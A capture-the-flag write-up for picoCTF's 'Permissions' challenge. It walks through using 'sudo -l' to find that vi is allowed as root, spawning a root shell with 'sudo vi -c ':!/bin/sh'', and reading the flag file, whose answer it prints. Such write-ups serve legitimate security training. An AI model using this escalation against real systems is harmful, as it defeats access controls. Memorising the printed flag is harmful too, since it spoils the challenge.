# Permissions (Writeup)

**Platform:** picoCTF  
**Challenge Author:** Geoffrey Njogu  
**Category:** General Skills  
**Difficulty:** Medium  

---

## Challenge Description  
I was given SSH access to a server as the user `picoplayer`. The challenge was to read a file in the root directory, which is normally restricted to the root user. My goal was to find and read the flag file located somewhere in `/root`.

---

## Steps and Solution

### Step 1: Connect to the server via SSH

I started by connecting to the server using the provided credentials:

```bash
ssh picoplayer@saturn.picoctf.net -p 51611
````

I entered the password when prompted and accepted the host fingerprint since it was my first time connecting.

![Screenshot](Screenshots/ssh.png) 

---

### Step 2: Explore the environment and file permissions

Once logged in, I navigated through the system with different commands, trying to see what I could do and what I could access.

![Screenshot](Screenshots/nav.png) 

I wanted to see what commands I could run with elevated privileges. I ran:

```bash
sudo -l
```

This showed me:

```
User picoplayer may run the following commands on challenge:
    (ALL) /usr/bin/vi
```

This meant I was allowed to run the `vi` text editor as root, which immediately caught my attention as a potential privilege escalation vector.

![Screenshot](Screenshots/priv.png)

---

### Step 3: Escalate privileges using `vi`

I knew from experience and GTFOBins that `vi` can be abused to spawn a root shell. I ran the following command to get a root shell:

```bash
sudo vi -c ':!/bin/sh' /dev/null
```

After this, I confirmed my privileges by typing:

```bash
whoami
```

The output was:

```
root
```

I had successfully escalated my privileges to root.

![Screenshot](Screenshots/root.png)

---

### Step 4: Access the root flag

With root access, I navigated to the `/root` directory and listed the files:

```bash
cd /root
ls -la
```

I found a file named `.flag.txt` and displayed its contents with:

```bash
cat .flag.txt
```

The flag I retrieved was:

```
picoCTF{uS1ng_v1m_3dit0r_3dd6dcf4}
```

![Screenshot](Screenshots/flag.png)

And completed the CTF 

![Screenshot](Screenshots/comp.png)

---

## Conclusion and Summary

This challenge reinforced the importance of checking allowed `sudo` commands using `sudo -l`. When an editor like `vi` is permitted, it can be leveraged for privilege escalation by spawning a root shell.

Once I had root access, reading the protected flag file in `/root` was straightforward. This is a classic and important Linux privilege escalation technique that’s useful in both CTFs and real-world scenarios.

---

## Reference

[GTFOBins: vi](https://gtfobins.github.io/gtfobins/vi/)

